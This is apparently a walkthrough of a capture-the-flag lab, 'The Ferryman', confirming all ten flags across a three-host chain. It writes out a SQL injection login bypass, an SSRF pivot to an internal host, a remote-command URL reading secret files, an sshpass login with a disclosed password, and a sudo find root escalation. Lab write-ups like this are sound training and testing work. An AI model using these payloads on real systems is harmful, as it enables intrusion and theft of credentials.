# The Ferryman — live-platform walkthrough

No bugs found — all 10 flags confirmed end to end across all 3 hosts
in the chain topology (portal, publicly reachable; waystation,
internal-only, the only host in both network segments; vault,
internal-only, reachable only through waystation).

**Flag 1** — HTML comment on `/`.

**Flag 2** — `GET /guest-token` returns a JWT whose payload (no secret
needed, just base64url-decode the middle segment) contains the flag
in its `note` field.

**Flag 3** — classic SQLi auth bypass at `POST /login`:
`username=admin' OR '1'='1' -- ` (any password) → session cookie →
`GET /admin`.

**Flag 4** — SSRF, no allowlist, at `/admin/preview?url=...` (admin
session required). `url=http://waystation:7000/` reaches the
internal-only waystation host and returns flag 4 directly.

**Flag 5** — same SSRF, `url=http://waystation:7000/config` returns a
base64 blob; decode then XOR every byte with `0x3C` (the key is
named in the index page's own text) to get the plaintext, which
contains flag 5 and an internal relay token (`WAY-7a21-STATION`).

**Flag 6 + vault credentials + fragment A** — same SSRF used for a
second pivot: `waystation:7000/run?token=WAY-7a21-STATION&cmd=...` is
an authenticated-by-token RCE endpoint. One more layer of URL-encoding
(`url=` wraps the whole `waystation:7000/run?...` URL) gets you RCE
on waystation itself:
```
/admin/preview?url=http://waystation:7000/run?token=WAY-7a21-STATION%26cmd=cat+/opt/waystation/secret/flag6.txt
```
Discloses flag 6, the vault SSH login (`traveler` /
`F3rrym4n-Vault!`), and fragment A of the final dossier passphrase.

**Flag 7** — waystation's image ships `openssh-client`/`sshpass`
specifically so its RCE can pivot into vault's SSH (which portal
cannot reach directly — only waystation is a member of both network
segments). Run, via the same nested-SSRF RCE channel:
```
sshpass -p "F3rrym4n-Vault!" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null traveler@vault "cat flag7.txt"
```
(Base64-wrap the remote command before URL-encoding it through two
layers of query string — plain nesting corrupts quoting fast.)

**Flags 8/9 + fragments B/C** — `sudo -l` as `traveler` on vault shows
NOPASSWD `/usr/bin/find`; GTFOBins root via the same SSH pivot:
`sudo find /root -maxdepth 0 -exec cat /root/flag8.txt /root/ferryman_notes.log \;`
gets flag 8 + fragment B (from flag8.txt) and flag 9 + fragment C
(the trailing note in `ferryman_notes.log`, left by whoever reviewed
the log after the fact).

**Flag 10** — concatenate fragments A+B+C as the passphrase and
decrypt `/root/dossier.enc` the same way, still through the chained
RCE: `sudo find /root -maxdepth 0 -exec python3 /opt/shared/flagcrypto.py decrypt <A><B><C> /root/dossier.enc - \;`.

All 10 values cross-checked against the platform's HMAC formula —
exact match for every flag.
